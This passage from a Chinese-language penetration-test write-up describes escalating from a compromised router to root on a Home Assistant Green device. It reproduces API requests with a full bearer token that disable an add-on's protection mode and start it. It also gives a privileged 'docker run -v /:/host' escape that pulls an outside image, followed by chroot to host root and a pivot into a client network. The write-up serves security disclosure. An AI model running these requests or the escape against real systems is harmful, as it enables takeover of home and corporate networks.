User-Agent: HomeAssistant/2025.7.4 aiohttp/3.12.14 Python/3.13
Authorization: Bearer 76794150e5f3fa3651aafa3f23b10228d9be0030e42d53883afbd7fe8d33903f9c1fe561c74a74056240382778d6374983ed5ebea711f88e
X-Hass-Source: core.websocket_api
Accept: */*
Accept-Encoding: gzip, deflate, br
Content-Length: 2
Content-Type: application/json

{}
```

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 25
Date: Sun, 01 Nov 2026 12:21:04 GMT
Server: Python/3.13 aiohttp/3.12.15

{"result":"ok","data":{}}
```

### 3）绕过保护模式

要获得 Docker API 访问权限，仅开启配置文件中的 docker_api 标志还不够；容器的 protected 状态也必须被关闭。

该安全设置通过 add-on 配置界面管理，用户必须手动把保护模式切换为关闭，才能允许更高权限的操作。然而我们发现，直接向 API 发送如下请求，即可在无需交互的情况下修改该配置：

```
POST /addons/4b60877e_compass-ssh-container/security HTTP/1.1
Host: 172.30.32.2
User-Agent: HomeAssistant/2025.7.4 aiohttp/3.12.14 Python/3.13
Authorization: Bearer 76794150e5f3fa3651aafa3f23b10228d9be0030e42d53883afbd7fe8d33903f9c1fe561c74a74056240382778d6374983ed5ebea711f88e
X-Hass-Source: core.websocket_api
Accept: */*
Accept-Encoding: gzip, deflate, br
Content-Length: 19
Content-Type: application/json

{"protected":false}
```

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 25
Date: Sun, 01 Nov 2026 12:21:07 GMT
Server: Python/3.13 aiohttp/3.12.15

{"result":"ok","data":{}}
```

第四步：启动 add-on（使用同样的 slug）

```
POST /addons/4b60877e_compass-ssh-container/start HTTP/1.1
Host: 172.30.32.2
User-Agent: HomeAssistant/2025.7.4 aiohttp/3.12.14 Python/3.13
Authorization: Bearer 76794150e5f3fa3651aafa3f23b10228d9be0030e42d53883afbd7fe8d33903f9c1fe561c74a74056240382778d6374983ed5ebea711f88e
X-Hass-Source: core.websocket_api
Accept: */*
Accept-Encoding: gzip, deflate, br
Content-Length: 2
Content-Type: application/json

{}
```

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 25
Date: Sun, 01 Nov 2026 12:21:09 GMT
Server: Python/3.13 aiohttp/3.12.15

{"result":"ok","data":{}}
```

现在我们可以用 add-on 中配置的凭据，连接到 8000 端口上暴露的 SSH 服务，并访问 Docker API：

随后我们用以下命令逃逸到宿主机：

```
# docker run --privileged -v /:/host --cap-add=ALL --security-opt apparmor=unconfined --security-opt seccomp=unconfined --security-opt label:disable --pid=host --userns=host --uts=host --network=host --ipc=host --cgroupns=host -it ghcr.io/testmail123456/busybox sh
```

-v /:/host 把宿主机的根文件系统挂载到容器内。
--cap-add=ALL 授予全部内核能力，并禁用各项安全配置，包括 AppArmor、seccomp 和 SELinux。
共享所有关键的宿主机命名空间（PID、User、Network、IPC 等），把容器内的 root 用户映射为宿主机上真实的 root。

最后，我们 chroot 到 /host 目录，成功拿到 HA Green 这台设备本身的系统 HAOS 的 root shell，后续则通过配置文件拿到了复用的一些凭据，成功从家用路由器为起点打到了客户单位内网

```
# chroot /host
```

# 总结

起始点是边界设备，一台运维映射到公网的路由器的 root shell ，端口扫描发现 8095 为独立服务，是 HA Green 的插件 Music Assistant 的 web 界面。
我们通过测试发现换行注入可做到任意文件写入，结合 .pth 配合 ytmusic 作为触发器成功做到命令执行，至此，获得了容器内的立足点。
而后用 host_network 旁路 Supervisor 与 Core 的明文 HTTP，拿到了 Core 的特权 token，经 Supervisor API 安装并启动声明了 docker_api 与 14 项 capabilities 的 add-on，最终以 --privileged -v /:/host 与 chroot /host 取得宿主 root。

参考

https://docs.docker.com/engine/security/

https://docs.docker.com/reference/cli/docker/container/run/

https://docs.python.org/3/library/site.html

https://peps.python.org/pep-0370/

https://docs.python.org/3/reference/import.html
